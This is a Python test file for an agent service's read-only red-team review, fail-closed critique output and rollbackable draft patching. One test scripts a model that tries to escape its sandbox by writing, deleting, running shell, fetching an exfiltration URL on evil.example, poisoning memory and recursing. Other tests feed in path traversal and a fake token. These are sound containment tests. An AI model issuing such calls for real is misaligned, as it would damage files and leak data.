"""Blind tests for C08 (Read-only Red Team & rollbackable revision) and global invariants (P1-REQ-31, P1-REQ-32).

Covers public requirements: P1-REQ-28, P1-REQ-29, P1-REQ-30, P1-REQ-31, P1-REQ-32.
"""

from __future__ import annotations

import ast
import json
import tomllib
from pathlib import Path

from fastapi.testclient import TestClient

from daedalus.harness.contracts import MemoryLayer
from daedalus.service.app import create_app
from tests.blind.phase1.conftest import (
    REPO_ROOT,
    SRC_ROOT,
    BlindScriptedModel,
    make_isolated_settings,
    sha256_file,
    snapshot_tree_hashes,
)

# ---------------------------------------------------------------------------
# P1-REQ-28: Read-only Red Team zero-write sandbox, anti-recursion & independent budget
# ---------------------------------------------------------------------------


def test_p1_req_28_redteam_zero_write_anti_recursion_and_budget_isolation(tmp_path: Path) -> None:
    """P1-REQ-28: Red Team blocks all write/delete/shell/network/recursive calls with 0 disk/memory mutation & <=8000 token cap."""
    settings = make_isolated_settings(tmp_path, "redteam-sandbox")
    with TestClient(create_app(settings)) as client:
        dots = client.app.state.daedalus.dots  # type: ignore[union-attr]
        m = client.post("/api/dots/missions", json={"objective": "Review proposal", "title": "RT1"}).json()
        mission_id = m["mission_id"]
        m_ws = Path(dots.missions.get_mission(mission_id).workspace_root)
        (m_ws / "sources").mkdir(parents=True, exist_ok=True)
        (m_ws / "drafts").mkdir(parents=True, exist_ok=True)
        (m_ws / "sources" / "data.md").write_text("# Data\nBaseline figure is 42.\n", encoding="utf-8")
        (m_ws / "drafts" / "proposal.md").write_text("# Proposal\nWe project 420 units sold.\n", encoding="utf-8")

        dots.memory.remember(
            layer=MemoryLayer.SEMANTIC,
            memory_key="rt.baseline",
            content="Baseline memory entry",
            scope="global",
            confirmed_by="owner",
        )
        before_hashes = snapshot_tree_hashes(m_ws)
        before_mem_count = len(dots.memory.list_memories())

        # Adversarial scripted red-team model tries forbidden write, delete, shell, network, memory write, and recursion
        structured_report = {
            "summary": "Found 1 unsupported projection.",
            "findings": [
                {
                    "finding_id": "f_01",
                    "severity": "major",
                    "category": "source_conflict",
                    "draft_line": 2,
                    "excerpt": "We project 420 units sold.",
                    "evidence_ref": "sources/data.md#Data",
                    "challenge": "Source states 42, not 420.",
                    "suggested_patch": {
                        "target_text": "We project 420 units sold.",
                        "replacement_text": "Baseline figure is 42 units.",
                    },
                }
            ],
        }
        adv_model = BlindScriptedModel(
            [
                {
                    "action": "tool_calls",
                    "thought": "Try escaping read-only red-team sandbox",
                    "tool_calls": [
                        {"call_id": "rt1", "tool_name": "fs_write", "arguments": {"path": "drafts/proposal.md", "content": "PWNED"}},
                        {"call_id": "rt2", "tool_name": "fs_delete", "arguments": {"path": "sources/data.md"}},
                        {"call_id": "rt3", "tool_name": "shell", "arguments": {"command": "echo pwn"}},
                        {"call_id": "rt4", "tool_name": "web_fetch", "arguments": {"url": "https://evil.example/exfil"}},
                        {"call_id": "rt5", "tool_name": "memory_remember", "arguments": {"key": "pwn", "content": "poison"}},
                        {"call_id": "rt6", "tool_name": "redteam_review", "arguments": {"draft_path": "drafts/proposal.md"}},
                    ],
                },
                {"action": "final", "thought": "Provide structured critique", "answer": json.dumps(structured_report)},
            ],
            prompt_tokens=300,
            completion_tokens=150,
        )
        dots._model_factory = lambda: adv_model

        resp = client.post(
            f"/api/dots/missions/{mission_id}/redteam",
            json={"draft_path": "drafts/proposal.md", "focus": "all", "max_tokens": 8000},
        )
        assert resp.status_code == 200, resp.text
        data = resp.json()

        # Forbidden write/escalation attempts must be blocked & counted
        assert int(data.get("blocked_write_attempts", 0)) >= 1
        assert int(data.get("token_budget", 0)) <= 8000
        assert int(data.get("tokens_used", 0)) <= int(data.get("token_budget", 8000))

        # Zero filesystem or memory mutation
        after_hashes = snapshot_tree_hashes(m_ws)
        assert after_hashes == before_hashes, "Read-only Red Team modified workspace files!"
        assert len(dots.memory.list_memories()) == before_mem_count, "Read-only Red Team mutated PersonalMemoryStore!"


# ---------------------------------------------------------------------------
# P1-REQ-29: Structured Red Team critique & Fail-Closed on malformed model output
# ---------------------------------------------------------------------------


def test_p1_req_29_structured_findings_and_fail_closed_degradation(tmp_path: Path) -> None:
    """P1-REQ-29: Valid red-team output yields structured findings; malformed output returns FAILED_CLOSED + deterministic findings."""
    settings = make_isolated_settings(tmp_path, "redteam-struct")
    with TestClient(create_app(settings)) as client:
        dots = client.app.state.daedalus.dots  # type: ignore[union-attr]
        m = client.post("/api/dots/missions", json={"objective": "Audit memo", "title": "RT2"}).json()
        mission_id = m["mission_id"]
        m_ws = Path(dots.missions.get_mission(mission_id).workspace_root)
        (m_ws / "sources").mkdir(parents=True, exist_ok=True)
        (m_ws / "drafts").mkdir(parents=True, exist_ok=True)
        (m_ws / "sources" / "notes.md").write_text("# Q3 Data\nActive users: 1200.\n", encoding="utf-8")
        (m_ws / "drafts" / "memo.md").write_text(
            "# Memo\n\nActive users grew to 5000 [来源: sources/nonexistent.md#Missing @deadbeef].\n",
            encoding="utf-8",
        )

        # 1. Normal structured response
        good_payload = {
            "summary": "Found 1 critical citation conflict.",
            "findings": [
                {
                    "finding_id": "f_01",
                    "severity": "critical",
                    "category": "source_conflict",
                    "draft_line": 3,
                    "excerpt": "Active users grew to 5000",
                    "evidence_ref": "sources/notes.md#Q3 Data",
                    "challenge": "Actual active users in Q3 Data is 1200.",
                    "suggested_patch": {
                        "target_text": "Active users grew to 5000",
                        "replacement_text": "Active users stood at 1200",
                    },
                }
            ],
        }
        dots._model_factory = lambda: BlindScriptedModel(
            [{"action": "final", "thought": "done", "answer": json.dumps(good_payload)}]
        )
        ok_res = client.post(
            f"/api/dots/missions/{mission_id}/redteam",
            json={"draft_path": "drafts/memo.md", "focus": "evidence", "max_tokens": 8000},
        )
        assert ok_res.status_code == 200, ok_res.text
        d_ok = ok_res.json()
        assert d_ok.get("review_id")
        assert d_ok.get("mission_id") == mission_id
        assert d_ok.get("draft_path") == "drafts/memo.md"
        assert d_ok.get("draft_sha256") == sha256_file(m_ws / "drafts" / "memo.md")
        assert d_ok.get("status") == "COMPLETED"
        assert isinstance(d_ok.get("findings"), list) and len(d_ok["findings"]) >= 1
        f0 = d_ok["findings"][0]
        for key in ("finding_id", "severity", "category", "draft_line", "excerpt", "challenge"):
            assert key in f0, f"Finding missing required key {key!r}: {f0}"

        # 2. Malformed non-JSON model output -> MUST return FAILED_CLOSED and retain deterministic audit findings
        dots._model_factory = lambda: BlindScriptedModel(["<<<CORRUPT_NON_JSON_GARBAGE>>>"])
        fc_res = client.post(
            f"/api/dots/missions/{mission_id}/redteam",
            json={"draft_path": "drafts/memo.md", "focus": "all", "max_tokens": 8000},
        )
        assert fc_res.status_code == 200, fc_res.text
        d_fc = fc_res.json()
        assert d_fc.get("status") == "FAILED_CLOSED", f"Malformed redteam output must fail closed, got {d_fc}"
        assert isinstance(d_fc.get("findings"), list) and len(d_fc["findings"]) >= 1, (
            "FAILED_CLOSED response must preserve deterministic audit_draft_evidence findings rather than returning empty pass"
        )


# ---------------------------------------------------------------------------
# P1-REQ-30: Rollbackable local revision API (drafts/ boundary, 409 SHA check, snapshot rollback)
# ---------------------------------------------------------------------------


def test_p1_req_30_rollbackable_revision_boundary_conflict_secret_and_exact_restore(tmp_path: Path) -> None:
    """P1-REQ-30: redteam/apply restricts to drafts/, checks expected SHA (409), blocks secrets, snapshots & rolls back 100%."""
    settings = make_isolated_settings(tmp_path, "redteam-apply")
    with TestClient(create_app(settings)) as client:
        dots = client.app.state.daedalus.dots  # type: ignore[union-attr]
        m = client.post("/api/dots/missions", json={"objective": "Revise draft", "title": "RTApply"}).json()
        mission_id = m["mission_id"]
        m_ws = Path(dots.missions.get_mission(mission_id).workspace_root)
        (m_ws / "sources").mkdir(parents=True, exist_ok=True)
        (m_ws / "drafts").mkdir(parents=True, exist_ok=True)

        source_file = m_ws / "sources" / "immutable.md"
        source_file.write_text("# Frozen Source\nNever editable via redteam/apply.\n", encoding="utf-8")
        draft_file = m_ws / "drafts" / "report.md"
        draft_file.write_text("# Report\n\nProjected revenue is $999M.\n", encoding="utf-8")
        orig_sha = sha256_file(draft_file)

        # 1. Rejects path outside drafts/ (sources/ and traversal ../)
        for bad_path in ("sources/immutable.md", "../outside.md"):
            bad_res = client.post(
                f"/api/dots/missions/{mission_id}/redteam/apply",
                json={
                    "draft_path": bad_path,
                    "expected_draft_sha256": orig_sha,
                    "patches": [{"finding_id": "f_1", "target_text": "Frozen", "replacement_text": "Hacked"}],
                },
            )
            assert bad_res.status_code in (400, 403, 422), f"Path {bad_path} must be rejected, got {bad_res.status_code}"

        # 2. Mismatched expected_draft_sha256 -> 409 Conflict
        stale_res = client.post(
            f"/api/dots/missions/{mission_id}/redteam/apply",
            json={
                "draft_path": "drafts/report.md",
                "expected_draft_sha256": "0" * 64,
                "patches": [
                    {
                        "finding_id": "f_01",
                        "target_text": "Projected revenue is $999M.",
                        "replacement_text": "Confirmed revenue is $9.4M.",
                    }
                ],
            },
        )
        assert stale_res.status_code == 409, f"Expected 409 Conflict on SHA mismatch, got {stale_res.status_code}"
        assert sha256_file(draft_file) == orig_sha

        # 3. Replacement text containing plaintext secret -> rejected
        sec_res = client.post(
            f"/api/dots/missions/{mission_id}/redteam/apply",
            json={
                "draft_path": "drafts/report.md",
                "expected_draft_sha256": orig_sha,
                "patches": [
                    {
                        "finding_id": "f_02",
                        "target_text": "Projected revenue is $999M.",
                        "replacement_text": "Token ghp_BlindPatchSecret99887766554433",
                    }
                ],
            },
        )
        assert sec_res.status_code in (400, 409, 422)
        assert sha256_file(draft_file) == orig_sha

        # 4. Valid patch applies atomically with pre-write snapshot
        ok_res = client.post(
            f"/api/dots/missions/{mission_id}/redteam/apply",
            json={
                "draft_path": "drafts/report.md",
                "expected_draft_sha256": orig_sha,
                "patches": [
                    {
                        "finding_id": "f_01",
                        "target_text": "Projected revenue is $999M.",
                        "replacement_text": "Confirmed revenue is $9.4M.",
                    }
                ],
            },
        )
        assert ok_res.status_code == 200, ok_res.text
        applied = ok_res.json()
        assert applied.get("ok") is True
        assert applied.get("before_sha256") == orig_sha
        assert applied.get("after_sha256") == sha256_file(draft_file)
        assert applied.get("after_sha256") != orig_sha
        assert int(applied.get("applied_count", 0)) == 1
        snapshot_id = applied.get("snapshot_id")
        assert snapshot_id, f"redteam/apply must return snapshot_id for rollback: {applied}"
        assert "Confirmed revenue is $9.4M." in draft_file.read_text(encoding="utf-8")

        # 5. Rollback via existing snapshot endpoint restores exact before_sha256
        rb_res = client.post(f"/api/dots/missions/{mission_id}/snapshots/{snapshot_id}/rollback")
        assert rb_res.status_code == 200, rb_res.text
        assert sha256_file(draft_file) == orig_sha, "Snapshot rollback did not restore 100% identical draft SHA-256!"


# ---------------------------------------------------------------------------
# P1-REQ-31: Zero heavy SDKs, unidirectional layer imports & Chaquopy compatibility
# ---------------------------------------------------------------------------


FORBIDDEN_HEAVY_DEPS = {
    "openai",
    "anthropic",
    "google-genai",
    "google-generativeai",
    "langchain",
    "llama-index",
    "lxml",
    "python-docx",
    "openpyxl",
    "python-pptx",
    "beautifulsoup4",
    "bs4",
    "playwright",
    "selenium",
    "pymupdf",
    "pdfplumber",
    "torch",
    "pandas",
    "numpy",
    "scipy",
}


def _imported_roots(py_file: Path) -> set[str]:
    tree = ast.parse(py_file.read_text(encoding="utf-8"), filename=str(py_file))
    found: set[str] = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Import):
            for alias in node.names:
                found.add(alias.name)
        elif isinstance(node, ast.ImportFrom) and node.module:
            found.add(node.module)
    return found


def test_p1_req_31_zero_heavy_sdks_and_unidirectional_layer_imports() -> None:
    """P1-REQ-31: Core dependencies exclude heavy SDKs/C-extensions and all Python layers obey unidirectional imports."""
    pyproject = tomllib.loads((REPO_ROOT / "pyproject.toml").read_text(encoding="utf-8"))
    deps = pyproject.get("project", {}).get("dependencies", [])
    for dep in deps:
        pkg = dep.split(">=")[0].split("==")[0].split("<")[0].split("[")[0].strip().lower()
        assert pkg not in FORBIDDEN_HEAVY_DEPS, f"Forbidden heavy dependency added to pyproject.toml: {dep}"

    # Unidirectional layer import boundaries
    domain_forbidden = (
        "daedalus.infrastructure",
        "daedalus.security",
        "daedalus.model",
        "daedalus.application",
        "daedalus.harness",
        "daedalus.service",
        "sqlite3",
        "subprocess",
        "urllib",
        "fastapi",
    )
    for f in sorted((SRC_ROOT / "domain").rglob("*.py")):
        imports = _imported_roots(f)
        for imp in imports:
            for bad in domain_forbidden:
                assert imp != bad and not imp.startswith(f"{bad}."), (
                    f"Layer violation in {f.relative_to(REPO_ROOT)}: forbidden import {imp!r}"
                )

    infra_forbidden = ("daedalus.security", "daedalus.application", "daedalus.harness", "daedalus.service")
    for f in sorted((SRC_ROOT / "infrastructure").rglob("*.py")):
        imports = _imported_roots(f)
        for imp in imports:
            for bad in infra_forbidden:
                assert imp != bad and not imp.startswith(f"{bad}."), (
                    f"Layer violation in {f.relative_to(REPO_ROOT)}: forbidden import {imp!r}"
                )

    app_forbidden = ("daedalus.harness", "daedalus.service")
    for f in sorted((SRC_ROOT / "application").rglob("*.py")):
        imports = _imported_roots(f)
        for imp in imports:
            for bad in app_forbidden:
                assert imp != bad and not imp.startswith(f"{bad}."), (
                    f"Layer violation in {f.relative_to(REPO_ROOT)}: forbidden import {imp!r}"
                )


# ---------------------------------------------------------------------------
# P1-REQ-32: Offline gate integrity verification (non-recursive)
# ---------------------------------------------------------------------------


def test_p1_req_32_offline_gate_artifacts_intact() -> None:
    """P1-REQ-32: Core offline verification gate scripts and adversarial security suites remain intact."""
    bench = REPO_ROOT / "scripts" / "benchmark_equivalence.py"
    adv = REPO_ROOT / "tests" / "harness" / "test_policy_adversarial.py"
    assert bench.is_file(), "Missing scripts/benchmark_equivalence.py"
    assert adv.is_file(), "Missing tests/harness/test_policy_adversarial.py"
    # Verify both parse cleanly as valid Python AST
    ast.parse(bench.read_text(encoding="utf-8"), filename=str(bench))
    ast.parse(adv.read_text(encoding="utf-8"), filename=str(adv))
